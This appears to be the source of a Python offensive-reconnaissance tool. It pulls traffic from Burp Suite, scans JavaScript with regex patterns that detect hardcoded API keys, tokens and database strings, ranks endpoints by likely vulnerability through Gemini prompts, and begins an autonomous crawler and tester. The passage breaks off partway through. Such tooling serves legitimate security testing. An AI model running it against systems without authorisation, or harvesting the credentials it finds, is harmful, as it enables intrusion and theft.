"""
ReconForge - AI Intelligence & Burp Suite MCP Engine
Handles JavaScript static extraction, AST/regex parsing, Burp Suite proxy/sitemap ingestion,
and Gemini LLM structured security analysis.
"""

import os
import re
import json
import asyncio
import logging
import datetime
import urllib.parse
from typing import Dict, List, Any, Optional
from pydantic import BaseModel, Field

try:
    import requests
except ImportError:
    requests = None

try:
    import jsbeautifier
except ImportError:
    jsbeautifier = None

try:
    from google import genai
    from google.genai import types
except ImportError:
    genai = None
    types = None

logger = logging.getLogger("reconforge.ai_engine")

# ---------------------------------------------------------------------------
# Common JS Vendor Blacklist (to avoid wasting tokens on React, jQuery, etc.)
# ---------------------------------------------------------------------------
VENDOR_PATTERNS = [
    r"react(-dom)?\.(production|development)?\.min\.js",
    r"jquery(-[0-9\.]+)?\.min\.js",
    r"vue(\.runtime)?\.min\.js",
    r"angular(-[0-9\.]+)?\.min\.js",
    r"lodash(-[0-9\.]+)?\.min\.js",
    r"bootstrap(\.bundle)?\.min\.js",
    r"fontawesome(-all)?\.min\.js",
    r"vendor\.[a-f0-9]+\.js",
    r"chunk-vendors\.[a-f0-9]+\.js",
    r"runtime\.[a-f0-9]+\.js",
    r"polyfills\.[a-f0-9]+\.js",
    r"google-analytics\.com",
    r"googletagmanager\.com",
]

def is_vendor_script(url_or_name: str) -> bool:
    """Checks if a JS file URL matches common third-party vendor libraries."""
    lower = url_or_name.lower()
    for pattern in VENDOR_PATTERNS:
        if re.search(pattern, lower):
            return True
    return False


# ---------------------------------------------------------------------------
# JavaScript AST & Heuristic Extraction
# ---------------------------------------------------------------------------
def extract_js_findings(js_code: str, source_file: str = "bundle.js") -> Dict[str, Any]:
    """
    Extracts hidden API routes, DOM sinks, secrets, and parameters from JavaScript code.
    Returns structured lists with file name, line estimates, severity, and explanations.
    """
    endpoints = []
    dom_sinks = []
    secrets = []
    parameters = set()
    seen_endpoints = set()

    # Split lines for line estimation
    lines = js_code.split("\n")

    def find_line_num(match_idx: int) -> int:
        # Approximate line number
        return js_code[:match_idx].count("\n") + 1

    # 1. API Endpoints / Routes
    route_regex = re.compile(r"""(?:["'`])((?:/api/|/v[0-9]+/|/rest/|/graphql|/auth/|/user/|/admin/|/internal/)[a-zA-Z0-9_\-\./\{\}:]+)(?:["'`])""")
    for match in route_regex.finditer(js_code):
        path = match.group(1)
        if len(path) > 3 and path not in seen_endpoints and not path.endswith((".png", ".jpg", ".css", ".svg", ".woff", ".woff2")):
            seen_endpoints.add(path)
            method = "GET"
            p_lower = path.lower()
            if any(k in p_lower for k in ["delete", "remove"]):
                method = "DELETE"
            elif any(k in p_lower for k in ["update", "edit", "put"]):
                method = "PUT"
            elif any(k in p_lower for k in ["create", "add", "login", "auth", "register", "submit", "token", "post"]):
                method = "POST"

            # Extract param names from {id} or :id or ?param=
            params = re.findall(r"\{([a-zA-Z0-9_]+)\}|:([a-zA-Z0-9_]+)", path)
            found_params = [p[0] or p[1] for p in params]
            for p in found_params:
                parameters.add(p)

            line_no = find_line_num(match.start())
            endpoints.append({
                "path": path,
                "method": method,
                "parameters": found_params,
                "source_file": source_file,
                "line": line_no,
                "description": f"Internal API route discovered in {os.path.basename(source_file)}:L{line_no}"
            })

    # Match Fetch/Axios URLs
    fetch_regex = re.compile(r"""(?:fetch|axios(?:\.get|\.post|\.put|\.delete)?)\s*\(\s*["'`](/[a-zA-Z0-9_\-\./]+)["'`]""", re.IGNORECASE)
    for match in fetch_regex.finditer(js_code):
        path = match.group(1)
        if path not in seen_endpoints and len(path) > 2:
            seen_endpoints.add(path)
            line_no = find_line_num(match.start())
            endpoints.append({
                "path": path,
                "method": "GET",
                "parameters": [],
                "source_file": source_file,
                "line": line_no,
                "description": f"Direct HTTP client invocation target at L{line_no}"
            })

    # 2. DOM Execution Sinks (DOM XSS / Client-side vulnerabilities)
    sink_defs = [
        (r"\.innerHTML\s*=", "innerHTML Assignment", "HIGH", "Direct assignment to innerHTML bypasses safe element construction and can lead to DOM XSS if source contains untrusted data."),
        (r"\.outerHTML\s*=", "outerHTML Assignment", "HIGH", "Replaces entire element markup directly with string input."),
        (r"document\.write(?:ln)?\s*\(", "document.write Sink", "HIGH", "document.write injects raw markup directly into document parser."),
        (r"(?:eval|new\s+Function)\s*\(", "eval / Function Constructor", "HIGH", "Dynamic JavaScript evaluation from string values allows arbitrary client-side code execution."),
        (r"location\.(?:href|assign|replace)\s*=\s*[^;\n]+", "Location Assignment Sink", "MEDIUM", "Dynamically setting location without strict scheme validation can trigger javascript: URIs or open redirects."),
        (r"window\.addEventListener\s*\(\s*['\"]message['\"]", "postMessage Event Listener", "MEDIUM", "Listens for cross-window messages. Requires explicit origin validation (event.origin)."),
    ]

    for pattern, title, severity, explanation in sink_defs:
        for match in re.finditer(pattern, js_code):
            idx = match.start()
            start = max(0, idx - 40)
            end = min(len(js_code), idx + 80)
            snippet = js_code[start:end].strip().replace("\n", " ")
            line_no = find_line_num(idx)

            dom_sinks.append({
                "sink": title,
                "severity": severity,
                "source_file": source_file,
                "line": line_no,
                "snippet": snippet,
                "explanation": explanation
            })
            if len(dom_sinks) >= 25:
                break

    # 3. Hardcoded Secrets & Tokens
    secret_defs = [
        (r"""(?i)(?:api_key|apikey|secret_key|app_secret|auth_token)\s*[:=]\s*["']([a-zA-Z0-9_\-\.]{16,64})["']""", "API / Secret Key", "HIGH", "Potential hardcoded secret or authentication credential exposed in client-side bundle."),
        (r"""(?i)(?:firebase|aws_key|s3_bucket|stripe_key|recaptcha_secret)\s*[:=]\s*["']([a-zA-Z0-9_\-\.]{12,64})["']""", "Service Credential", "MEDIUM", "Cloud or external service configuration token found in client code."),
        (r"""(?:Bearer\s+[a-zA-Z0-9\-\._~\+\/]{20,}=*)""", "Bearer Token", "HIGH", "Static Bearer authorization header detected in frontend source."),
    ]

    for pattern, cat, severity, explanation in secret_defs:
        for match in re.finditer(pattern, js_code):
            idx = match.start()
            snippet = match.group(0)[:90]
            line_no = find_line_num(idx)
            secrets.append({
                "category": cat,
                "severity": severity,
                "source_file": source_file,
                "line": line_no,
                "snippet": snippet,
                "explanation": explanation
            })
            if len(secrets) >= 15:
                break

    # 4. Extract query and body parameters
    param_regex = re.compile(r"""(?i)(?:params|query|data|body)\s*[:=]\s*\{([^}]+)\}""")
    for match in param_regex.finditer(js_code):
        body = match.group(1)
        found_keys = re.findall(r"""([a-zA-Z0-9_]{2,30})\s*:""", body)
        for k in found_keys:
            if k.lower() not in ["true", "false", "null", "undefined", "function", "return"]:
                parameters.add(k)

    return {
        "endpoints": endpoints[:50],
        "dom_sinks": dom_sinks[:25],
        "secrets": secrets[:20],
        "parameters": sorted(list(parameters))[:30]
    }


# ---------------------------------------------------------------------------
# Burp Suite Bridge Client (MCP SSE Protocol & REST fallback)
# ---------------------------------------------------------------------------
class BurpClient:
    """Connects to Burp Suite Native MCP Server (Port 9876) or REST API."""
    def __init__(self, base_url: str = "http://127.0.0.1:9876", api_key: str = ""):
        self.base_url = base_url.rstrip("/")
        self.api_key = api_key

    def test_connection(self) -> Dict[str, Any]:
        """Tests whether the Burp Suite MCP Server or REST API is alive and reachable."""
        candidate_urls = [self.base_url]
        if "9876" not in self.base_url:
            candidate_urls.append("http://127.0.0.1:9876")
        if "1337" not in self.base_url:
            candidate_urls.append("http://127.0.0.1:1337")

        for u in candidate_urls:
            url_clean = u.rstrip("/")
            # 1. Test for Native Burp MCP Server (Server-Sent Events)
            try:
                r = requests.get(f"{url_clean}/", stream=True, timeout=2)
                content_type = r.headers.get("Content-Type", "")
                if "text/event-stream" in content_type:
                    self.base_url = url_clean
                    return {
                        "status": "connected",
                        "mode": "burp_native_mcp",
                        "details": f"Connected to Burp Suite MCP Server at {url_clean} (SSE Protocol active, 27 Burp tools accessible).",
                        "active_url": url_clean
                    }
            except Exception:
                pass

            # 2. Test for Burp REST API (/v0.1/version)
            # Ensure it is actually Burp and not a random web server returning SPA html
            headers = {}
            if self.api_key:
                headers["Authorization"] = f"Bearer {self.api_key}"
            try:
                r = requests.get(f"{url_clean}/v0.1/version", headers=headers, timeout=2)
                body = r.text.strip()
                if r.status_code == 200 and not body.startswith("<!DOCTYPE") and ("version" in body or "burp" in body.lower() or "portswigger" in str(r.headers).lower()):
                    self.base_url = url_clean
                    return {
                        "status": "connected",
                        "mode": "burp_rest_api",
                        "details": f"Connected to Burp REST API at {url_clean} ({r.text[:80]}).",
                        "active_url": url_clean
                    }
            except Exception:
                pass

        return {
            "status": "disconnected",
            "message": f"Could not connect to Burp Suite at {self.base_url} or port 9876. In Burp Suite, make sure the 'MCP' tab has 'Enabled' turned ON (Server port: 9876)."
        }

    def fetch_burp_traffic_raw(self, count: int = 300, domain: str = "") -> List[Dict[str, Any]]:
        """
        Queries Burp Suite's MCP Server tool for proxy HTTP history.
        Uses 'get_proxy_http_history_regex' when domain is provided for targeted, high-precision retrieval.
        """
        import asyncio
        try:
            # Expand max event size in httpx2 and mcp SSE parser to 50MB to prevent SSEError on large JS/HTTP responses
            try:
                import httpx2._sse
                httpx2._sse.DEFAULT_MAX_EVENT_SIZE_BYTES = 50 * 1024 * 1024
            except Exception:
                pass

            from mcp.client import sse
            fn = getattr(sse.sse_within_origin, '__wrapped__', sse.sse_within_origin)
            if hasattr(fn, '__kwdefaults__') and fn.__kwdefaults__:
                fn.__kwdefaults__['max_event_size'] = 50 * 1024 * 1024

            from mcp.client.sse import sse_client
            from mcp import ClientSession
        except ImportError:
            return []

        # Determine target MCP URL (check 9876 first if current url is 1337)
        target_mcp_url = self.base_url
        if "1337" in target_mcp_url:
            target_mcp_url = "http://127.0.0.1:9876"

        # Normalize domain to match against Host header cleanly
        dom_clean = domain.strip().lower()
        if "://" in dom_clean:
            dom_clean = urllib.parse.urlparse(dom_clean).netloc
        dom_clean = dom_clean.split(":")[0].strip("/")

        async def _query(url):
            async with sse_client(f"{url.rstrip('/')}/") as (read, write):
                async with ClientSession(read, write) as session:
                    await session.initialize()
                    # 1. Try targeted regex query if domain provided
                    if dom_clean:
                        try:
                            # Search by escaped domain
                            regex_pattern = re.escape(dom_clean)
                            res = await session.call_tool(
                                "get_proxy_http_history_regex",
                                arguments={"count": max(count, 200), "offset": 0, "regex": regex_pattern}
                            )
                            if res and res.content and len(res.content[0].text.strip()) > 10:
                                return res
                        except Exception as re_err:
                            logger.info(f"Burp regex tool call fallback ({re_err})")

                    # 2. General proxy history query
                    res = await session.call_tool("get_proxy_http_history", arguments={"count": count, "offset": 0})
                    return res

        try:
            loop = asyncio.new_event_loop()
            try:
                res = loop.run_until_complete(_query(target_mcp_url))
            except Exception:
                # Fallback to port 9876
                if target_mcp_url != "http://127.0.0.1:9876":
                    res = loop.run_until_complete(_query("http://127.0.0.1:9876"))
                    self.base_url = "http://127.0.0.1:9876"
                else:
                    raise
            loop.close()

            items = []
            if res and res.content:
                text_data = res.content[0].text
                for block in text_data.split("\n\n"):
                    block = block.strip()
                    if not block:
                        continue
                    try:
                        obj = json.loads(block)
                        req = obj.get("request", "")
                        resp = obj.get("response", "")

                        lines = req.split("\r\n")
                        first_line = lines[0] if lines else ""
                        parts = first_line.split(" ")
                        method = parts[0] if parts else "GET"
                        path = parts[1] if len(parts) > 1 else "/"

                        host = ""
                        referer = ""
                        for l in lines:
                            l_low = l.lower()
                            if l_low.startswith("host:"):
                                host = l.split(":", 1)[1].strip()
                            elif l_low.startswith("referer:"):
                                referer = l.split(":", 1)[1].strip()

                        full_url = f"https://{host}{path}" if host else path

                        status = 200
                        if resp.startswith("HTTP/"):
                            st_parts = resp.split("\r\n")[0].split(" ")
                            if len(st_parts) > 1 and st_parts[1].isdigit():
                                status = int(st_parts[1])

                        # Extract response body
                        resp_body = ""
                        if "\r\n\r\n" in resp:
                            resp_body = resp.split("\r\n\r\n", 1)[1]

                        items.append({
                            "host": host,
                            "path": path,
                            "url": full_url,
                            "referer": referer,
                            "method": method,
                            "status": status,
                            "request_raw": req,
                            "response_raw": resp,
                            "response_body": resp_body,
                        })
                    except Exception:
                        continue
            return items
        except Exception as e:
            logger.error(f"Error querying Burp MCP traffic: {e}")
            return []

    def get_javascript_files_with_code(self, domain: str) -> List[Dict[str, Any]]:
        """
        Retrieves all captured JavaScript files for the domain along with their cached code.
        Does NOT make external requests.
        """
        traffic = self.fetch_burp_traffic_raw(count=400, domain=domain)
        dom_clean = domain.lower().strip()

        scripts = []
        seen_urls = set()

        for item in traffic:
            host = item.get("host", "").lower()
            path = item.get("path", "").lower()
            resp = item.get("response_raw", "").lower()
            referer = item.get("referer", "").lower()

            # Match if domain is in host OR if the asset was referred by this domain
            match_domain = (dom_clean in host) or (dom_clean in referer)
            if dom_clean and not match_domain:
                continue

            # Check if this item is a JavaScript file
            is_js = (
                path.endswith((".js", ".mjs", ".ts")) or
                ".js?" in path or
                "application/javascript" in resp or
                "text/javascript" in resp
            )

            if is_js and item["url"] not in seen_urls:
                seen_urls.add(item["url"])
                # If code is minified and jsbeautifier available, format it
                raw_code = item.get("response_body", "")
                if jsbeautifier and raw_code and len(raw_code) < 300000:
                    try:
                        opts = jsbeautifier.default_options()
                        opts.indent_size = 2
                        raw_code = jsbeautifier.beautify(raw_code[:150000], opts)
                    except Exception:
                        raw_code = raw_code[:150000]

                scripts.append({
                    "url": item["url"],
                    "filename": os.path.basename(item["path"].split("?")[0]) or "script.js",
                    "status": item["status"],
                    "code": raw_code,
                    "size": len(raw_code)
                })

        return scripts

    def get_domain_endpoints(self, domain: str) -> List[Dict[str, Any]]:
        """
        Retrieves and dedupes all HTTP endpoints for a domain from Burp proxy traffic.
        """
        traffic = self.fetch_burp_traffic_raw(count=500, domain=domain)
        dom_clean = domain.lower().strip()

        endpoints_map = {}

        for item in traffic:
            host = item.get("host", "").lower()
            path = item.get("path", "")
            method = item.get("method", "GET")

            if dom_clean and dom_clean not in host:
                continue

            # Clean endpoint path (strip query params for clean routing)
            clean_path = path.split("?")[0] if "?" in path else path

            # Skip binary and static media noise
            if clean_path.endswith((".png", ".jpg", ".jpeg", ".gif", ".svg", ".woff", ".woff2", ".ttf", ".ico", ".css")):
                continue

            # Extract query parameters
            query_params = []
            if "?" in path:
                query_str = path.split("?", 1)[1]
                query_params = list(urllib.parse.parse_qs(query_str).keys())

            key = f"{method}:{clean_path}"
            if key not in endpoints_map:
                endpoints_map[key] = {
                    "method": method,
                    "endpoint": clean_path,
                    "full_url": item.get("url", ""),
                    "host": item.get("host", ""),
                    "parameters": query_params,
                    "status": item.get("status", 200),
                    "request_sample": item.get("request_raw", "")[:300],
                    "response_sample": item.get("response_raw", "")[:300],
                }
            else:
                # Merge parameters
                for p in query_params:
                    if p not in endpoints_map[key]["parameters"]:
                        endpoints_map[key]["parameters"].append(p)

        return list(endpoints_map.values())


# ---------------------------------------------------------------------------
# Compass AI Risk Triage & Endpoint Ranking
# ---------------------------------------------------------------------------
def rank_endpoints_heuristically(endpoints: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
    """Heuristic assessment of endpoints based on security attack surface patterns."""
    ranked = []

    for ep in endpoints:
        path = ep.get("endpoint", "")
        method = ep.get("method", "GET")
        params = ep.get("parameters", [])
        p_lower = path.lower()

        issue_type = "API Exposure"
        risk_score = "LOW"
        why = "Standard web endpoint observed in proxy traffic."

        # Check for IDOR candidates
        if any(re.search(r"/(?:user|account|order|invoice|profile|item|document|file)/[0-9a-f\-]+", p_lower) or
               any(p.lower() in ["id", "user_id", "account_id", "uid", "doc_id", "file_id"] for p in params)):
            issue_type = "IDOR"
            risk_score = "HIGH"
            why = "Direct object reference parameter identified in path/query without explicit access-control context."

        # Check for Auth / Admin Bypass
        elif any(k in p_lower for k in ["/admin", "/auth/login", "/auth/token", "/reset-password", "/priv", "/internal", "/setup"]):
            issue_type = "Auth Bypass"
            risk_score = "HIGH"
            why = "Administrative or credential state endpoint. High-priority target for privilege boundary verification."

        # Check for SSRF
        elif any(p.lower() in ["url", "dest", "redirect", "uri", "target", "webhook", "fetch", "domain"] for p in params):
            issue_type = "SSRF"
            risk_score = "HIGH"
            why = "Accepts external destination or URL parameter, prime vector for Server-Side Request Forgery."

        # Check for SQLi / Injection
        elif any(p.lower() in ["query", "q", "search", "filter", "sort", "order", "where", "select"] for p in params):
            issue_type = "SQLi / Injection"
            risk_score = "MEDIUM"
            why = "Dynamic search or filter parameter. Candidate for structured query injection or input mishandling."

        # Check for Mass Assignment / State Change
        elif method in ["POST", "PUT", "PATCH"] and any(k in p_lower for k in ["/update", "/create", "/edit", "/user", "/settings"]):
            issue_type = "Mass Assignment"
            risk_score = "MEDIUM"
            why = "State-modifying endpoint accepting payload. Test for unauthorized role or property elevation."

        # Check for XSS
        elif any(p.lower() in ["msg", "message", "title", "text", "name", "comment", "bio"] for p in params):
            issue_type = "XSS"
            risk_score = "MEDIUM"
            why = "Reflected string parameter candidate. Check for unencoded reflection in DOM or response."

        elif len(params) > 0:
            issue_type = "Parameter Tampering"
            risk_score = "LOW"
            why = f"Accepts dynamic parameters: {', '.join(params[:3])}."

        ranked.append({
            "method": method,
            "endpoint": path,
            "parameters": params,
            "suspected_issue": issue_type,
            "risk_score": risk_score,
            "why": why,
            "full_url": ep.get("full_url", ""),
            "status": ep.get("status", 200)
        })

    # Sort: HIGH -> MEDIUM -> LOW
    severity_order = {"HIGH": 0, "MEDIUM": 1, "LOW": 2, "INFO": 3}
    ranked.sort(key=lambda x: severity_order.get(x["risk_score"], 99))
    return ranked


def rank_endpoints_with_ai(endpoints: List[Dict[str, Any]], domain: str, api_key: str, model_name: str = "gemini-3.1-flash-lite") -> List[Dict[str, Any]]:
    """Uses Google Gemini to rank endpoints based on attack surface and vulnerability likelihood."""
    if not api_key or not genai:
        return rank_endpoints_heuristically(endpoints)

    # Prepare compact prompt
    ep_summaries = []
    for ep in endpoints[:40]:
        ep_summaries.append({
            "method": ep["method"],
            "endpoint": ep["endpoint"],
            "parameters": ep["parameters"],
            "status": ep["status"]
        })

    prompt = f"""
You are an expert security engineer ranking attack surface triage priority for '{domain}'.
Given these observed HTTP endpoints captured from Burp Suite, analyze each and return a JSON array ranking them by testing value:
[
  {{
    "method": "GET",
    "endpoint": "/api/users/123",
    "parameters": ["id"],
    "suspected_issue": "IDOR",
    "risk_score": "HIGH",
    "why": "Single-line reason why this endpoint is suspicious or interesting."
  }}
]
Allowed risk_score: "HIGH", "MEDIUM", "LOW".
Allowed suspected_issue: "IDOR", "SQLi", "SSRF", "XSS", "Auth Bypass", "Mass Assignment", "BOLA", "Information Disclosure".
"""

    try:
        client = genai.Client(api_key=api_key)
        resp = client.models.generate_content(
            model=model_name or "gemini-3.1-flash-lite",
            contents=[prompt, json.dumps(ep_summaries)],
            config=types.GenerateContentConfig(
                response_mime_type="application/json",
                temperature=0.2
            )
        )
        data = json.loads(resp.text)
        if isinstance(data, list) and len(data) > 0:
            severity_order = {"HIGH": 0, "MEDIUM": 1, "LOW": 2, "INFO": 3}
            data.sort(key=lambda x: severity_order.get(x.get("risk_score", "LOW"), 99))
            return data
    except Exception as e:
        logger.warning(f"Gemini ranking failed ({e}), falling back to heuristic ranking.")

    return rank_endpoints_heuristically(endpoints)


def generate_deep_endpoint_advisory(endpoint_data: Dict[str, Any], api_key: str, model_name: str = "gemini-3.1-flash-lite") -> str:
    """Generates an in-depth security advisory with verification steps and remediation code."""
    method = endpoint_data.get("method", "GET")
    path = endpoint_data.get("endpoint", "")
    params = endpoint_data.get("parameters", [])
    issue = endpoint_data.get("suspected_issue", "Vulnerability")
    why = endpoint_data.get("why", "")

    if api_key and genai:
        try:
            client = genai.Client(api_key=api_key)
            prompt = f"""
Provide an in-depth security explainer for an offensive security researcher testing this endpoint from Burp Suite:
- Method: {method}
- Endpoint: {path}
- Parameters: {', '.join(params) if params else 'None'}
- Suspected Vulnerability: {issue}
- Observation: {why}

Provide structured output:
1. Impact Analysis (What could an attacker achieve?)
2. Step-by-Step Manual Verification Guide (How to safely confirm in Burp Repeater)
3. Defensive Remediation & Code Patch (Concrete secure code snippet)
"""
            resp = client.models.generate_content(
                model=model_name or "gemini-3.1-flash-lite",
                contents=prompt
            )
            return resp.text
        except Exception:
            pass

    # Heuristic fallback
    return f"""### Security Advisory: {issue} on `{method} {path}`

#### 1. Impact Analysis
This endpoint handles dynamic state or identifiers (`{', '.join(params) if params else path}`). If authorization checks or server-side input validation are insufficient, this endpoint may expose sensitive records, allow privilege escalation, or permit unauthorized actions.

#### 2. Manual Verification in Burp Suite Repeater
1. Send the request for `{path}` to **Burp Repeater** (`Ctrl + R`).
2. Test Parameter Tampering: Modify parameter values (e.g., change IDs to other users' IDs to verify tenant isolation).
3. Test Authorization: Re-issue the request with authorization headers removed or replaced with a secondary user's session token.
4. Check Response: Inspect if server returns sensitive data (200 OK) or strictly enforces 401 Unauthorized / 403 Forbidden.

#### 3. Defensive Remediation
- Enforce strict server-side authorization checks verifying that the authenticated session owns the requested object.
- Apply contextual output encoding and parameterized queries.
- Never rely on client-side role assertions or hidden parameters for security enforcement.
"""




# =============================================================================
# AUTO-TESTER ENGINE  v2  (Burp-optional, independent crawler)
# =============================================================================

class AutoTester:
    """
    Autonomous AI-driven security tester.
    Phase 1: Independent HTTP crawler  (no Burp required)
    Phase 2: AI test planner via Gemini
    Phase 3: Active test execution via direct HTTP (requests)
    Phase 4: OOB/SSRF via Burp Collaborator (optional)
    Phase 5: Final AI report
    Burp MCP is consulted passively in Phase 1 for extra context;
    any Burp error is caught, logged, and silently skipped.
    """

    PHASE_RECON    = "recon"
    PHASE_PLAN     = "plan"
    PHASE_TEST     = "test"
    PHASE_OOB      = "oob"
    PHASE_REPORT   = "report"

    # ------------------------------------------------------------------ init
    def __init__(self, run_id: int, target: str, gemini_key: str, gemini_model: str,
                 burp_url: str, burp_key: str, update_fn):
        self.run_id       = run_id
        self.target       = target.strip().rstrip("/")
        self.gemini_key   = gemini_key
        self.gemini_model = gemini_model or "gemini-3.1-flash-lite"
        self.burp_url     = burp_url or "http://127.0.0.1:9876"
        self.burp_key     = burp_key or ""
        self.update_fn    = update_fn
        self._log         = []
        self._findings    = []
        # Parsed from target
        raw = self.target
        if not raw.startswith("http"):
            raw = "https://" + raw
        self._base_url  = raw.rstrip("/")
        from urllib.parse import urlparse as _up
        _p = _up(self._base_url)
        self._host      = _p.hostname or ""
        self._scheme    = _p.scheme or "https"
        self._port      = _p.port or (443 if self._scheme == "https" else 80)
        self._use_https = (self._scheme == "https")

    # -------------------------------------------------- logging helpers
    def _emit(self, msg: str, level: str = "info", phase: str = ""):
        entry = {
            "ts":    datetime.datetime.utcnow().strftime("%Y-%m-%dT%H:%M:%SZ"),
            "level": level,
            "phase": phase or self.PHASE_RECON,
            "msg":   msg
        }
        self._log.append(entry)
        logger.info("[AutoTester #%d] [%s] %s", self.run_id, level, msg)
        self.update_fn(self.run_id, list(self._log), list(self._findings),
                       phase or self.PHASE_RECON)

    def _add_finding(self, title: str, severity: str, endpoint: str,
                     evidence: str, description: str, cwe: str = ""):
        f = {
            "title":       title,
            "severity":    severity,
            "endpoint":    endpoint,
            "evidence":    str(evidence)[:350],
            "description": description,
            "cwe":         cwe
        }
        self._findings.append(f)
        self._emit(f"\U0001f534 FINDING: {title} [{severity}] on {endpoint}",
                   "warning", self.PHASE_TEST)
        self.update_fn(self.run_id, list(self._log), list(self._findings),
                       self.PHASE_TEST)

    # -------------------------------------------------- safe JSON parser
    @staticmethod
    def _safe_json(raw: str, label: str = "") -> Optional[Any]:
        """Parse JSON, tolerating Burp 'Extra data' multi-JSON responses."""
        if not raw:
            return None
        try:
            return json.loads(raw)
        except json.JSONDecodeError:
            # Burp sometimes returns concatenated JSON objects; grab first
            try:
                decoder = json.JSONDecoder()
                obj, _ = decoder.raw_decode(raw.strip())
                return obj
            except Exception as e2:
                logger.debug("JSON parse skip (%s): %s — %s", label, e2, raw[:80])
                return None

    # -------------------------------------------------- HTTP session
    def _make_session(self) -> Optional[Any]:
        """Return a requests.Session with reasonable timeouts, TLS tolerant."""
        if not requests:
            return None
        s = requests.Session()
        s.verify = False          # targets may have self-signed certs
        s.max_redirects = 3
        s.headers.update({
            "User-Agent": "Mozilla/5.0 (ReconForge Security Scanner)",
            "Accept":     "text/html,application/json,*/*"
        })
        return s

    def _req(self, session, method: str, path: str, **kwargs) -> Optional[Any]:
        """Safe wrapper around session.request — returns Response or None."""
        if not session:
            return None
        url = path if path.startswith("http") else self._base_url + path
        try:
            r = session.request(method, url, timeout=10, allow_redirects=True, **kwargs)
            return r
        except Exception as e:
            logger.debug("_req %s %s: %s", method, url, e)
            return None

    # ===================================================================
    # PHASE 1 — INDEPENDENT RECON CRAWLER
    # ===================================================================

    def _crawl(self, session) -> List[Dict]:
        """
        Aggressive recon crawler v2.
        - Discovers links, forms, JS-referenced paths
        - Probes 120+ common sensitive/admin paths
        - Parses JS files for hardcoded secrets, internal endpoints, API keys
        - Flags endpoints that return 200 for anonymous when they shouldn't
        Returns list of endpoint dicts.
        """
        from urllib.parse import urljoin, urlparse, parse_qs

        visited    = set()
        discovered = {}   # key -> endpoint dict

        def _record(method, url, params=None, form_data=None, raw_headers="", status=0):
            p    = urlparse(url)
            path = p.path or "/"
            qs   = parse_qs(p.query)
            key  = f"{method}:{path}"
            if key in discovered:
                return
            has_id = bool(re.search(r'/\d{3,}(/|$)', path))
            admin_kw = ["admin","manage","superuser","internal","staff","config","system"]
            looks_admin = any(k in path.lower() for k in admin_kw)
            discovered[key] = {
                "method":       method,
                "path":         path,
                "url":          url,
                "params":       list(qs.keys()) + list((params or {}).keys()),
                "forms":        form_data or [],
                "has_id":       has_id,
                "looks_admin":  looks_admin,
                "raw_headers":  raw_headers,
                "status":       status,
            }
            # Flag: admin path returned 200 anonymously
            if looks_admin and status == 200:
                self._add_finding(
                    f"Exposed Admin/Privileged Endpoint: {path}",
                    "HIGH",
                    f"{method} {path}",
                    f"HTTP 200 — anonymous request returned success on privileged-looking path.",
                    f"Path '{path}' contains admin/privileged keywords and returned HTTP 200 "
                    f"to an unauthenticated request. Access control may be missing.",
                    "CWE-285"
                )

        def _extract_links(base_url, html_text):
            links = []
            # href links
            for m in re.finditer(r'href=["\']([^"\'#?]{1,200})', html_text):
                href = m.group(1).strip()
                full = urljoin(base_url, href)
                if urlparse(full).hostname == self._host and full not in visited:
                    links.append(full)
            # src attributes
            for m in re.finditer(r'src=["\']([^"\'#?]{1,200})', html_text):
                href = m.group(1).strip()
                full = urljoin(base_url, href)
                if urlparse(full).hostname == self._host and full not in visited:
                    links.append(full)
            # JS API path patterns
            for m in re.finditer(r'["\'](/(?:api|v\d|graphql|rest)[^"\'?\s]{1,120})', html_text):
                full = self._base_url + m.group(1)
                links.append(full)
            # fetch / axios / XHR patterns
            for m in re.finditer(
                r'(?:fetch|axios\.(?:get|post|put|patch|delete)|XMLHttpRequest)\s*[\.(]\s*["\']([^"\']+)',
                html_text):
                href = m.group(1).strip()
                if href.startswith("/"):
                    links.append(self._base_url + href)
                elif href.startswith("http") and self._host in href:
                    links.append(href)
            return links

        def _extract_forms(base_url, html_text):
            forms = []
            for fm in re.finditer(
                r'<form[^>]*>(.*?)</form>', html_text, re.IGNORECASE | re.DOTALL):
                action_m = re.search(r'action=["\']([^"\']*)["\']', fm.group(0), re.IGNORECASE)
                method_m = re.search(r'method=["\'](\w+)["\']', fm.group(0), re.IGNORECASE)
                action = urljoin(base_url, action_m.group(1) if action_m else base_url)
                method = method_m.group(1).upper() if method_m else "GET"
                fields = {}
                for inp in re.finditer(r'<input[^>]*name=["\']([^"\']+)["\']', fm.group(1)):
                    t = re.search(r'type=["\']([^"\']+)["\']', inp.group(0))
                    fields[inp.group(1)] = "test" if not t or t.group(1) != "file" else "__file__"
                for sel in re.finditer(r'<select[^>]*name=["\']([^"\']+)["\']', fm.group(1)):
                    fields[sel.group(1)] = "1"
                for ta in re.finditer(r'<textarea[^>]*name=["\']([^"\']+)["\']', fm.group(1)):
                    fields[ta.group(1)] = "test"
                forms.append({"action": action, "method": method, "fields": fields,
                              "has_file": "__file__" in fields.values()})
            return forms

        def _parse_js(js_text, source_url):
            """Scan JS content for secrets, internal hosts, hidden endpoints."""
            secret_patterns = [
                (r'(?:api[_-]?key|apikey|api[_-]?secret)\s*[:=]\s*["\']([^"\']{8,})["\']', "API Key"),
                (r'(?:secret|password|passwd|token)\s*[:=]\s*["\']([^"\']{8,})["\']', "Secret/Password"),
                (r'(?:aws[_-]?access[_-]?key|aws[_-]?secret)\s*[:=]\s*["\']([A-Za-z0-9+/]{16,})["\']', "AWS Key"),
                (r'(?:private[_-]?key|privatekey)\s*[:=]\s*["\']([^"\']{8,})["\']', "Private Key"),
                (r'AIza[0-9A-Za-z\-_]{35}', "Google API Key"),
                (r'ghp_[0-9A-Za-z]{36}', "GitHub PAT"),
                (r'sk-[a-zA-Z0-9]{48}', "OpenAI Key"),
                (r'ey[A-Za-z0-9\-_]+\.[A-Za-z0-9\-_]+\.[A-Za-z0-9\-_]+', "JWT Token"),
                (r'(?:mongodb|postgres|mysql|redis)://[^\s"\'<>]{8,}', "DB Connection String"),
            ]
            for pat, label in secret_patterns:
                for m in re.finditer(pat, js_text, re.IGNORECASE):
                    val = m.group(0)[:80]
                    self._emit(f"[Recon/JS] \U0001f511 Potential {label} in {source_url}: {val}", "warning", self.PHASE_RECON)
                    self._add_finding(
                        f"Hardcoded {label} in JavaScript",
                        "HIGH",
                        source_url,
                        f"Pattern matched: {val}",
                        f"JavaScript file contains what appears to be a hardcoded {label}. "
                        f"This could allow unauthorized access if the key is valid.",
                        "CWE-312"
                    )
            # Internal hostnames / private IP references
